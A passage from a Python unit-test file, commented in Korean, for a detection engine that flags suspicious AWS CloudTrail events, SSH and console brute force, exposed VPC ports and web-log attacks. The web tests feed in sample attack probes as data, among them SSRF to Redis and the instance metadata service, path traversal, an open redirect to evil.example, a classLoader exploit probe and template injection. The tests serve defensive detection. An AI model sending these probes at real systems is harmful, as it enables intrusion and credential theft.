                                                           params={"dBInstanceIdentifier": "db", "skipFinalSnapshot": True})]))
        # 저장용 params는 앞 8개 키·400자로 잘린다. 뒤쪽에 있어도 전체 파라미터로 판단해야 한다
        long = {f"k{i}": "x" * 60 for i in range(9)} | {"skipFinalSnapshot": True}
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "DeleteDBInstance", "rds", params=long)]))

    def test_serverless_external_permission_and_layers(self):
        self.assertIn("CT_SERVERLESS_CHANGE", aws_rules([ct(0, "AddPermission20150331v2", "lambda",
                                                            params={"functionName": "f", "principal": "*"},
                                                            recipientAccountId=ACCT)]))
        self.assertIn("CT_SERVERLESS_CHANGE", aws_rules([ct(0, "UpdateFunctionConfiguration20150331v2", "lambda",
                                                            params={"functionName": "f", "layers": ["arn:aws:lambda:x"]})]))
        self.assertNotIn("CT_SERVERLESS_CHANGE", aws_rules([ct(0, "UpdateFunctionConfiguration20150331v2", "lambda",
                                                               params={"functionName": "f", "timeout": 30})]))


class RuleValidation(unittest.TestCase):
    def test_positive_and_negative(self):
        for rule, (pos, neg) in CASES.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, pos(), f"{rule}: 걸려야 하는 예에서 안 걸림")
                self.assertNotIn(rule, neg(), f"{rule}: 걸리면 안 되는 예에서 걸림")


if __name__ == "__main__":
    unittest.main()


class PantherDevFixes(unittest.TestCase):
    """Panther A 반(11/25)에서 드러난 오탐 두 가지. 입력은 합성."""

    def test_saml_and_role_console_login_not_no_mfa(self):
        saml = ct(0, "ConsoleLogin", "signin", additionalEventData={
            "MFAUsed": "No", "SamlProviderArn": f"arn:aws:iam::{ACCT}:saml-provider/okta"})
        sso = ct(0, "ConsoleLogin", "signin", ident=role(), additionalEventData={"MFAUsed": "No"})
        self.assertNotIn("CT_CONSOLE_NO_MFA", aws_rules([saml]))
        self.assertNotIn("CT_CONSOLE_NO_MFA", aws_rules([sso]))
        self.assertIn("CT_CONSOLE_NO_MFA", aws_rules([ct(0, "ConsoleLogin", "signin", ident=ROOT_ID,
                                                         additionalEventData={"MFAUsed": "No"})]))

    def test_event_selectors_only_when_logging_shrinks(self):
        full = {"trailName": "t", "eventSelectors": [{"readWriteType": "All", "includeManagementEvents": True}]}
        write_only = {"trailName": "t", "eventSelectors": [{"readWriteType": "WriteOnly", "includeManagementEvents": True}]}
        no_mgmt = {"trailName": "t", "eventSelectors": [{"readWriteType": "All", "includeManagementEvents": False}]}
        self.assertNotIn("CT_LOGGING_TAMPER", aws_rules([ct(0, "PutEventSelectors", "cloudtrail", params=full)]))
        self.assertIn("CT_LOGGING_TAMPER", aws_rules([ct(0, "PutEventSelectors", "cloudtrail", params=write_only)]))
        self.assertIn("CT_LOGGING_TAMPER", aws_rules([ct(0, "PutEventSelectors", "cloudtrail", params=no_mgmt)]))

    def test_key_quarantine_is_not_persistence(self):
        r = aws_rules([ct(0, "PutUserPolicy", params={"userName": "dev",
                                                     "policyName": "AWSExposedCredentialPolicy_DO_NOT_REMOVE"})])
        self.assertIn("CT_KEY_EXPOSED", r)
        self.assertNotIn("CT_IAM_PERSISTENCE", r)

    def test_sso_managed_saml_and_external_kms(self):
        sso = {"type": "AssumedRole", "arn": f"arn:aws:sts::{ACCT}:assumed-role/AWSServiceRoleForSSO/sso"}
        self.assertNotIn("CT_IAM_PERSISTENCE", aws_rules([ct(0, "UpdateSAMLProvider", ident=sso,
                                                             params={"sAMLProviderArn": "x"})]))
        self.assertIn("CT_IAM_PERSISTENCE", aws_rules([ct(0, "UpdateSAMLProvider", params={"sAMLProviderArn": "x"})]))
        ext = {"bucketName": "data", "key": "a",
               "x-amz-server-side-encryption-aws-kms-key-id": "arn:aws:kms:us-east-1:444455556666:key/k"}
        own = dict(ext, **{"x-amz-server-side-encryption-aws-kms-key-id": f"arn:aws:kms:us-east-1:{ACCT}:key/k"})
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "CopyObject", "s3", params=ext, recipientAccountId=ACCT)]))
        self.assertNotIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "CopyObject", "s3", params=own, recipientAccountId=ACCT)]))

    def test_catalog_consensus_additions(self):
        """여러 공개 규칙 목록(Sigma·Elastic·Splunk)이 함께 다루는 API(11/26 대조)."""
        self.assertIn("CT_DATA_EXPORT", aws_rules([ct(0, "CreateInstanceExportTask", "ec2", params={"instanceId": "i-1"})]))
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "DeleteImportedKeyMaterial", "kms", params={"keyId": "k"})]))
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "DeleteFileSystem", "elasticfilesystem",
                                                           params={"fileSystemId": "fs-1"})]))
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "PutBucketVersioning", "s3", params={
            "bucketName": "d", "VersioningConfiguration": {"Status": "Enabled", "MfaDelete": "Disabled"}})]))
        self.assertIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT, params={
            "keyId": "k", "policy": '{"Statement":[{"Principal":{"AWS":"arn:aws:iam::444455556666:root"}}]}'})]))
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT, params={
            "keyId": "k", "policy": '{"Statement":[{"Principal":{"AWS":"arn:aws:iam::%s:root"}}]}' % ACCT})]))
        self.assertIn("CT_KEY_EXPOSED", aws_rules([ct(0, "GetCallerIdentity", "sts", userAgent="TruffleHog")]))
        self.assertNotIn("CT_KEY_EXPOSED", aws_rules([ct(0, "GetCallerIdentity", "sts", userAgent="aws-cli/2.15")]))


class CoverageAdditions20261129(unittest.TestCase):
    """2026-11-29 탐지 범위 보강: 기존 규칙에 더한 조건마다 걸려야 하는 예(새 규칙은 위 CASES에 있다)."""
    O = "999988887777"

    def test_cloudtrail_additions(self):
        O = self.O
        cases = {
            "CT_IAM_PERSISTENCE": [ct(0, n) for n in ("AttachGroupPolicy", "PutGroupPolicy", "CreateOpenIDConnectProvider",
                                                      "DeleteRolePermissionsBoundary", "CreateServiceSpecificCredential",
                                                      "UploadSSHPublicKey")]
                                  + [ct(0, "CreateAccountAssignment", "sso"), ct(0, "CreateAccessEntry", "eks"),
                                     ct(0, "UpdateAccessKey", params={"status": "Active", "accessKeyId": "AKIAX"})],
            "CT_ROOT_USAGE": [ct(0, "AssumeRoot", "sts")],
            "CT_ACCOUNT_SECURITY": [ct(0, "AcceptHandshake", "organizations")],
            "CT_SG_OPENED": [ct(0, "AuthorizeSecurityGroupIngress", "ec2", params={"ipPermissions": {"items": [
                {"ipv6Ranges": {"items": [{"cidrIpv6": "::/0"}]}}]}})],
            "CT_DEFENSE_IMPAIR": [ct(0, "ModifyInstanceMetadataOptions", "ec2", params={
                "ModifyInstanceMetadataOptionsRequest": {"HttpTokens": "optional", "InstanceId": "i-1"}})],
            "CT_DATA_EXPORT": [ct(0, "CreateTrafficMirrorSession", "ec2")],
            "CT_RESOURCE_HIJACK": [ct(0, "UpdateAccountSendingEnabled", "ses", params={"enabled": True}),
                                   ct(0, "SetSMSAttributes", "sns", params={"attributes": {"DefaultSMSType": "Promotional"}})],
        }
        for rule, evs in cases.items():
            for e in evs:
                self.assertIn(rule, aws_rules([e]), (rule, e.action))
        public = [
            ct(0, "CreateFunctionUrlConfig", "lambda", params={"functionName": "f", "authType": "NONE"}),
            ct(0, "CreateVpcPeeringConnection", "ec2", recipientAccountId=ACCT, params={"peerOwnerId": O}),
            ct(0, "AssociateResourceShare", "ram", recipientAccountId=ACCT, params={"principals": [O]}),
            ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT, params={
                "keyId": "k", "policy": '{"Statement":[{"Effect":"Allow","Principal":{"AWS":"*"},"Action":"kms:*"}]}'}),
        ]
        for e in public:
            self.assertIn("CT_RESOURCE_PUBLIC", aws_rules([e]), e.action)
        for name in ("CreateVolume", "CopySnapshot"):
            self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, name, "ec2", recipientAccountId=ACCT, params={
                "kmsKeyId": f"arn:aws:kms:us-east-1:{O}:key/x"})]), name)

    def test_cloudtrail_additions_negative(self):
        # 같은 계정 키·인증 있는 URL·키 끄기·우리 계정 피어링은 걸리지 않음
        self.assertNotIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "CreateVolume", "ec2", recipientAccountId=ACCT, params={
            "kmsKeyId": f"arn:aws:kms:us-east-1:{ACCT}:key/x"})]))
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "CreateFunctionUrlConfig", "lambda",
                                                              params={"functionName": "f", "authType": "AWS_IAM"})]))
        self.assertNotIn("CT_IAM_PERSISTENCE", aws_rules([ct(0, "UpdateAccessKey", params={"status": "Inactive"})]))
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "CreateVpcPeeringConnection", "ec2",
                                                              recipientAccountId=ACCT, params={"peerOwnerId": ACCT})]))

    def test_kms_policy_string_with_newlines(self):
        # Panther 시험 기록의 실제 모양: policy가 줄바꿈이 든 JSON 문자열
        pol = '{\n    "Statement": [\n        {\n            "Principal": {\n                "AWS": "*"\n            }}]}'
        self.assertIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT,
                                                          params={"keyId": "k", "policy": pol})]))
        own = pol.replace('"*"', f'"arn:aws:iam::{ACCT}:root"')
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT,
                                                             params={"keyId": "k", "policy": own})]))

    def test_kms_star_principal_restricted_by_condition_is_not_public(self):
        # Panther "KMS Key Restricted Access (Should Not Alert)" 모양: Principal "*"이지만 aws:PrincipalOrgID로 좁힘
        st = {"Effect": "Allow", "Principal": "*", "Action": "kms:Decrypt", "Resource": "*"}
        org = json.dumps({"Statement": [st | {"Condition": {"StringEquals": {"aws:PrincipalOrgID": "o-abc"}}}]}, indent=4)
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT,
                                                             params={"keyId": "k", "policy": org})]))
        # 범위를 좁히지 않는 조건(예: 시각)만 있으면 여전히 공개
        other = json.dumps({"Statement": [st | {"Condition": {"DateGreaterThan": {"aws:CurrentTime": "2026-01-01"}}}]})
        self.assertIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT,
                                                          params={"keyId": "k", "policy": other})]))
        deny = json.dumps({"Statement": [st | {"Effect": "Deny"}]})
        self.assertNotIn("CT_RESOURCE_PUBLIC", aws_rules([ct(0, "PutKeyPolicy", "kms", recipientAccountId=ACCT,
                                                             params={"keyId": "k", "policy": deny})]))

    def test_get_parameters_batch_counts_each_name(self):
        many = {"names": [f"/app/p{i}" for i in range(10)], "withDecryption": True}
        few = {"names": [f"/app/p{i}" for i in range(4)], "withDecryption": True}
        self.assertIn("CT_SECRET_ACCESS", aws_rules([ct(0, "GetParameters", "ssm", params=many)]))
        self.assertNotIn("CT_SECRET_ACCESS", aws_rules([ct(0, "GetParameters", "ssm", params=few)]))

    def test_console_spray(self):
        def fail(i, user):
            return ct(i, "ConsoleLogin", "signin", sec=30, responseElements={"ConsoleLogin": "Failure"},
                      ident={"type": "IAMUser", "userName": user})
        self.assertIn("CT_CONSOLE_BRUTE", aws_rules([fail(i, u) for i, u in enumerate(("alice", "bob", "carol"))]))
        self.assertNotIn("CT_CONSOLE_BRUTE", aws_rules([fail(i, u) for i, u in enumerate(("alice", "bob"))]))

    def test_ssh_distributed(self):
        lines = [ssh(i, "fail", ip=f"203.0.113.{i + 1}", user="root") for i in range(10)]
        self.assertIn("SSH_BRUTE_FORCE", aws_rules(parse_sshauth("\n".join(lines), year=2026)))
        self.assertNotIn("SSH_BRUTE_FORCE", aws_rules(parse_sshauth("\n".join(lines[:9]), year=2026)))

    def test_vpc_db_port_exposed(self):
        self.assertIn("VPC_REMOTE_ADMIN_EXPOSED", aws_rules(parse_vpcflow(vpc(0, ATK, 51000, 3306))))
        self.assertNotIn("VPC_REMOTE_ADMIN_EXPOSED", aws_rules(parse_vpcflow(vpc(0, ATK, 51000, 443))))

    def test_web_additions(self):
        hits = {
            "WEBLOG_TRAVERSAL": "/app/..;/manager/html",
            "WEBLOG_SSRF": "/fetch?url=gopher://127.0.0.1:6379/_x",
            "WEBLOG_SSRF_IMDS": "/fetch?url=http://2852039166/latest/meta-data/",
            "WEBLOG_OPEN_REDIRECT": "/login?next=//evil.example",
            "WEBLOG_EXPLOIT_PROBE": "/?x=class.module.classLoader.resources.context",
            "WEBLOG_SENSITIVE_FILE": "/actuator/env",
            "WEBLOG_INJECTION_OTHER": "/p?name={{7*7}}",
        }
        for rule, path in hits.items():
            self.assertIn(rule, web_rules([acc(0, path)]), (rule, path))
        self.assertNotIn("WEBLOG_OPEN_REDIRECT", web_rules([acc(0, "/login?next=/home")]))

    def test_credential_stuffing_and_xmlrpc(self):
        stuff = [acc(i * 3 + j, "/login.php", method="POST", sec=5, ip=f"203.0.113.{i + 1}")
                 for i in range(10) for j in range(3)]
        self.assertIn("WEBLOG_AUTH_BRUTE", web_rules(stuff))
        self.assertNotIn("WEBLOG_AUTH_BRUTE", web_rules(stuff[:29]))
        self.assertIn("WEBLOG_AUTH_BRUTE", web_rules([acc(i, "/xmlrpc.php", method="POST") for i in range(10)]))
